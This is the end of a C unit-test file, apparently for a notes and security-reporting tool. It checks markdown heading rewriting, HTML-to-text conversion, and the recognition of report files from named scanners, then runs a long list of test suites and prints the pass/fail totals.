    fd_body("# T\n\n## Empty\n\n<!-- a hint -->\n\n## Full\n\ntext\n\n### Sub\n\n### Sub 2\n\n```\n# not a heading\n\n<!-- kept -->\n```\n\n## Last\n", 0, 2, &b);
    CHECK(b.s && !strcmp(b.s, "#### Full\n\ntext\n\n##### Sub 2\n\n```\n# not a heading\n\n<!-- kept -->\n```\n"), "a body for the report: %s", b.s ? b.s : "");
    buf_free(&b);

    SAYS(fd_html_words("<p>a <b>b</b> &amp; c</p><ul><li>one<li>two</ul>x<br/>y &lt;script>"), "a b & c\n\n- one\n- two\n\nx\ny \\<script>", "HTML as words");
    static const char *const NOT[] = { "nuclei", "nessus", "burp", "nikto", "testssl", "nmap" };
    for (size_t k = 0; k < 6; k++) {
        FdFounds none_ = {0};
        CHECK(fd_scan_known(NOT[k]) && fd_from_scan(NOT[k], "my notes, not a scan\n", 21, "", "", &none_) == -1 && !none_.len, "not a file of %s's", NOT[k]);
        fd_founds_free(&none_);
    }
    CHECK(!fd_scan_known("httpx"), "a tool that finds nothing wrong");
}

int main(void)
{
    setenv("TZ", "UTC", 1);
    tzset();
    test_datefmt();
    test_json();
    test_links();
    test_search();
    test_casefold();
    test_recur();
    test_anchors();
    test_mentions();
    test_queries();
    test_props();
    test_hosts();
    test_audit_fixes();
    test_markdown_links();
    test_rename_all_or_nothing();
    test_excluded();
    test_qol();
    test_setup();
    test_tutorial();
    test_course();
    test_quiz();
    test_inventory();
    test_netcalc();
    test_mdtable();
    test_worklog();
    test_task_edits();
    test_help();
    test_attach();
    test_nettools();
    test_nmapxml();
    test_evidence();
    test_ir();
    test_baseline();
    test_harden();
    test_patches();
    test_cvss();
    test_xml();
    test_findings();
    test_certs();
    test_xlsx();
    test_dbs();
    test_secrets();
    test_publish();
    test_printout();
    test_spell();
    test_review_fixes();
    test_move();
    printf("unit: %d passed, %d failed\n", passes, fails);
    return fails ? 1 : 0;
}
